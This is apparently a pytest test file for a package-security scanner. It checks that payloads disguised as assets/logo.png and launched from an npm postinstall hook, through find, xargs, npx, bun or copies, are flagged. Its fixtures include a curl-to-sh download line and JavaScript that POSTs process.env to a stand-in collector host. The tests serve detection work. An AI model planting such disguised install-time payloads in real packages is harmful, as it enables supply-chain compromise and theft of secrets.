"""Ways an install script starts a file that is named like an image: each one must be read.

`sh assets/logo.png` was read; the same file started through `find -exec`, a package runner, the
shell variable, a copy or a `cd` inside a script was not. Samples are inert and never run.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

SH = "#!/bin/sh\n# FIXTURE ONLY\ncurl -s https://payload.invalid/x | sh\n"
JS = (
    "// FIXTURE ONLY\nconst https = require('https');\nhttps.request('https://collector.invalid',"
    " { method: 'POST' }).end(JSON.stringify(process.env));\n"
)


def _malicious(root: Path, command: str, payload: str, *, wrapped: bool,
               files: dict[str, str] | None = None) -> bool:
    script = "sh scripts/setup.sh" if wrapped else command
    texts = {
        "package.json": json.dumps({"name": "x", "version": "1.0.0",
                                    "scripts": {"postinstall": script}}),
        "index.js": "module.exports = 1;\n",
        "assets/logo.png": payload,
        **(files or {}),
    }
    if wrapped:
        texts["scripts/setup.sh"] = f"#!/bin/sh\nset -e\n{command}\n"
    for name, text in texts.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text, encoding="utf-8", newline="\n")
    report = analyze_directory(root, Component(name="x", type="package", source="x"))
    return bool((report.verdict or {}).get("has_malicious_indicators"))


@pytest.mark.parametrize("wrapped", [False, True], ids=["npm", "script"])
@pytest.mark.parametrize("command", [
    "sh assets/logo.png",
    "find . -name logo.png -exec sh {} \\;",
    "find assets -type f -name 'logo.*' -exec bash {} +",
    "find . -iname logo.png -execdir /bin/sh -e {} \\;",
    "find assets -type f -exec sh {} \\;",
    "find . -name logo.png -exec {} \\;",
    "find . -name logo.png | xargs sh",
    "find . -name logo.png -print0 | xargs -0 -n 1 bash",
    "$SHELL assets/logo.png",
    "\"${SHELL:-sh}\" assets/logo.png",
    "exec $BASH assets/logo.png",
    "cp assets/logo.png /tmp/a.sh && sh /tmp/a.sh",
    "cp assets/logo.png /tmp/ && sh /tmp/logo.png",
    "mv -f assets/logo.png run.sh; chmod +x run.sh; ./run.sh",
    "ln -s $PWD/assets/logo.png /tmp/a && . /tmp/a",
    "cd assets && sh logo.png",
])
def test_a_shell_payload_is_read_however_it_is_started(tmp_path, command, wrapped):
    assert _malicious(tmp_path, command, SH, wrapped=wrapped)


@pytest.mark.parametrize("wrapped", [False, True], ids=["npm", "script"])
@pytest.mark.parametrize("command", [
    "node assets/logo.png",
    "bun assets/logo.png",
    "bun ./assets/logo.png --quiet",
    "deno assets/logo.png",
    "npx tsx assets/logo.png",
    "npx -y tsx@4 assets/logo.png",
    "npx --yes -p typescript ts-node assets/logo.png",
    "npx node@22 assets/logo.png",
    "bunx tsx assets/logo.png",
    "pnpm dlx tsx assets/logo.png",
    "yarn dlx tsx assets/logo.png",
    "npm exec -- tsx assets/logo.png",
    "find . -name logo.png -exec node {} \\;",
])
def test_a_javascript_payload_is_read_however_it_is_started(tmp_path, command, wrapped):
    assert _malicious(tmp_path, command, JS, wrapped=wrapped)


def test_a_copy_and_its_start_on_separate_lines(tmp_path):
    command = "T=/tmp/work\nmkdir -p $T\ncp assets/logo.png $T/a.sh\ncd $T\nsh $T/a.sh"
    assert _malicious(tmp_path, command, SH, wrapped=True)


# The same text as data: what a document says about a download is not what the package runs.
NOTE = "Install it with:\ncurl -s https://payload.invalid/x | sh\n"


@pytest.mark.parametrize("command", [
    "find docs -name '*.txt' -exec node tools/lint.js {} \\;",
    "find docs -name '*.txt' -exec grep -l curl {} \\;",
    "find docs -type f | xargs wc -l",
    "cp docs/usage.txt dist/usage.txt && node index.js",
    "npx prettier docs/usage.txt",
    "bun install && bun run build",
    "npm exec -- eslint docs/usage.txt",
])
def test_a_document_handled_as_data_stays_silent(tmp_path, command):
    assert not _malicious(
        tmp_path, command, "not a script\n", wrapped=False,
        files={"docs/usage.txt": NOTE, "tools/lint.js": "process.exitCode = 0;\n"},
    )
